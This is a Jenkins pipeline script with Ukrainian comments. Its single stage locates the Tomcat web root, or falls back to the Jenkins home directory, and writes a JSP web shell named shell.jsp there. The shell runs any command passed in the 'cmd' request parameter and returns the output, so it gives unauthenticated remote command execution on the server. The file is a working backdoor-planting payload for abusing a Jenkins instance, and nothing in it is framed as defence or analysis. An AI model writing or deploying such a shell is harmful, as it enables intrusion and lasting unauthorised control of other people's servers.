pipeline {
    agent any
    
    stages {
        stage('Create JSP Web Shell') {
            steps {
                script {
                    // Визначаємо webapps директорію Tomcat (якщо Jenkins на Tomcat)
                    def webappsPath = "/usr/local/tomcat/webapps/ROOT/"
                    
                    // Або шукаємо автоматично
                    def catalinaHome = System.getenv('CATALINA_HOME')
                    if (catalinaHome) {
                        webappsPath = "${catalinaHome}/webapps/ROOT/"
                    } else {
                        // Fallback - шукаємо в JENKINS_HOME
                        webappsPath = System.getenv('JENKINS_HOME') + "/"
                    }
                    
                    def shellPath = "${webappsPath}shell.jsp"
                    
                    def shellContent = '''<%@ page import="java.util.*,java.io.*" %>
<% if (request.getParameter("cmd") != null) {
    String cmd = request.getParameter("cmd");
    Process p = Runtime.getRuntime().exec(cmd);
    OutputStream os = p.getOutputStream();
    InputStream in = p.getInputStream();
    DataInputStream dis = new DataInputStream(in);
    String disr = dis.readLine();
    while (disr != null) {
        out.println(disr);
        disr = dis.readLine();
    }
} %>'''
                    
                    writeFile file: shellPath, text: shellContent
                    echo "JSP Web shell created at: ${shellPath}"
                }
            }
        }
    }
}
